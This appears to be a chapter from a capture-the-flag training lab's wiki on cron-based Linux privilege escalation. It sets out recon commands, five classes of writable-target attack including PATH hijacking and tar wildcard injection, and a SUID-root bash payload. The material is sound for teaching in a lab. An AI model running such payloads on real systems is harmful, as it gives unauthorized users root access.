# Chapter 02 — The 60-Second Window (Cron Privesc)

> **Host:** `hollow-backup-01` (compose service `target-cron`)
> **Foothold:** `labuser1` / `password123`
> **Objective:** become **root** and read `/root/flag.txt`
> **Difficulty:** ★☆☆☆ → ★★★☆ (five independent paths)

New here? Start at [[Home]] and [[Getting-Started]]. Already finished [[Chapter-01-Overview]]? Good — the shape of the hunt changes.

---

## 1. Mission brief

Hollow Industries' nightly **backup server** runs itself. Scheduled jobs tidy logs, archive data and ship backups around the clock, and nobody has logged in for weeks. That is the problem: the automation leans on scripts, configs and directories whose permissions quietly rotted, and no human was watching.

You already have a foothold as `labuser1`. Intel says this box leans on **cron**, and every scheduled job runs as **root**. Your job is to find something root touches on a timer that you can write to — and make root run your code instead.

The flag lives at `/root/flag.txt`. Only root can read it. Format: `R2R{...}`.

---

## 2. Cron in one paragraph

**cron** is Linux's clockwork. It reads schedule files (`/etc/crontab`, drop-ins in `/etc/cron.d/`, per-user tables via `crontab -e`) and, every minute, fires the jobs whose time has come. The rule that matters: **a cron job runs with the privileges of whoever owns the schedule.** Every schedule on this box is owned by root, so every job runs as root. Change *what one of those jobs reaches for* — a script, a sourced config, a drop directory, a bare command, a filename a wildcard expands to — and you have changed what **root** runs. For the full map of cron pitfalls, see [[Cron-Privesc-Reference]].

---

## 3. Patience is the tool

Chapter 01 was instant: run a SUID binary, get root. Chapter 02 is **asynchronous**. Every path is the same three-beat loop:

1. **Plant** your payload (edit a file, drop a file, craft a filename).
2. **Wait** up to **60 seconds** for the next tick.
3. **Collect** your root — a root shell, or the flag.

If nothing happens on the first tick, re-check your write permissions and the clock, then wait one more minute. Jobs fire every minute (`* * * * *`), so the longest you ever wait for feedback is 60 seconds.

---

## 4. Recon starter — read the clock

Find what runs on a schedule, and as whom:

```bash
cat /etc/crontab 2>/dev/null
ls -la /etc/cron.d/
cat /etc/cron.d/* 2>/dev/null
crontab -l 2>/dev/null
```

Walking through those, one flag at a time:

| Command | What it does |
|---|---|
| `cat /etc/crontab` | Prints the system-wide cron table. Entries carry an explicit user column (often `root`). |
| `2>/dev/null` | Redirects **stderr** (file descriptor `2`) to the null device — hides "No such file" noise on recon sweeps. |
| `ls -la /etc/cron.d/` | Long-format (`-l`) listing including dotfiles (`-a`). Shows every drop-in with owner, mode and size; each one here is `root:root 0644`. |
| `cat /etc/cron.d/*` | Prints the body of every drop-in: schedule, user, command. |
| `crontab -l` | Lists **your own** crontab (`-l` = list). Empty here, but a reflex worth keeping. |

For every file, directory, or command those jobs touch, run the real test — the perms test:

```bash
ls -la <that script>              # is the file writable by me?
ls -ld <that directory>           # is the directory writable by me?
```

`-l` gives you the long form (mode, owner, group); `-d` on `ls` makes it describe the **directory itself** rather than its contents. Anything root reaches for that **you can write** is a way in. If you have `pspy` in your kit, run it to watch cron fire in real time without needing root.

---

## 5. The five stations

Each station is a different *class* of cron mistake. The schedule entries themselves are fine (root-owned, mode `0644`) — the rot is always in **what the job touches**. Figure out the attack from the name; open the station page when you are ready.

| # | Station | Lesson | Difficulty |
|---|---|---|:---:|
| A | [[C02-Station-A-Writable-Cron-Script]] | A root cron script is itself world-writable — edit the script, edit what root runs. | ★☆☆☆ |
| B | [[C02-Station-B-Writable-Sourced-Config]] | A locked root script `source`s a writable config. Inputs are code too. | ★★☆☆ |
| C | [[C02-Station-C-Writable-Drop-Dir]] | A root job runs every `*.sh` in a world-writable drop directory. | ★★☆☆ |
| D | [[C02-Station-D-Cron-PATH-Hijack]] | The cron sets `PATH=` with a writable dir first; the job calls a bare command. | ★★☆☆ |
| E | [[C02-Station-E-Tar-Wildcard-Injection]] | `tar czf ... *` in a writable data dir — filenames become `tar` options. | ★★★☆ |

### Difficulty ladder

- **A ★☆☆☆** — warm-up. Read the mode, append one line, wait.
- **B, C, D ★★☆☆** — one layer of indirection: a sourced file, a drop dir, a `PATH` lookup. You must read the script, not just the schedule.
- **E ★★★☆** — the twist. You are abusing **the shell's own glob expansion**. See it once and you see it everywhere.

---

## 6. How to connect

From the repo root (on your host):

```bash
make up-cron                     # build + start attacker + target-cron
make attacker                    # drop into the attacker container
```

Then from inside the attacker:

```bash
ssh labuser1@target-cron         # password: password123
```

Or jump straight in without SSH:

```bash
docker exec -it -u labuser1 target-cron bash
```

`-it` keeps an interactive TTY attached; `-u labuser1` switches to the foothold user.

---

## 7. How to reset

Blew up the box? Lost track of which files you edited? Rebuild it clean in one command:

```bash
make reset-cron
```

Under the hood that runs `docker compose up -d --build --force-recreate target-cron` — a forced rebuild of only the cron target. Your attacker container, kit and notes are untouched.

---

## 8. The universal payload

Every station ends with root running a shell command on your behalf. On this box, that command is almost always the same shape:

```bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
```

Piece by piece:

- `cp /bin/bash /tmp/rootbash` — copies the system shell to a path you can later execute as `labuser1`.
- `chmod 6777 /tmp/rootbash` — mode **`6777`**: the leading `6` is SUID (`4`) + SGID (`2`); the `777` is rwx for everyone. Because **root** ran this `chmod`, the copy is now SUID-root.

Then, back in your `labuser1` shell:

```bash
/tmp/rootbash -p
```

`-p` tells bash to **preserve the effective UID** instead of dropping privileges on startup. Without it, bash notices `euid != uid` and demotes itself; with it, you keep `euid=0` and the shell is root:

```text
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) ...
rootbash-5.2# cat /root/flag.txt
R2R{...}
```

The *why* behind every piece of this — SUID bits, why `cp` + `chmod` beats a reverse shell on a backup server, how to detect the drop — is unpacked in [[C02-Station-A-Writable-Cron-Script]].

---

## 9. Next

Open **[[C02-Station-A-Writable-Cron-Script]]** and land your first root on this box. When you are done, walk B through E yourself — each one is a different flavour of the same lesson: *root trusted a writable thing, and the clock did the rest.*
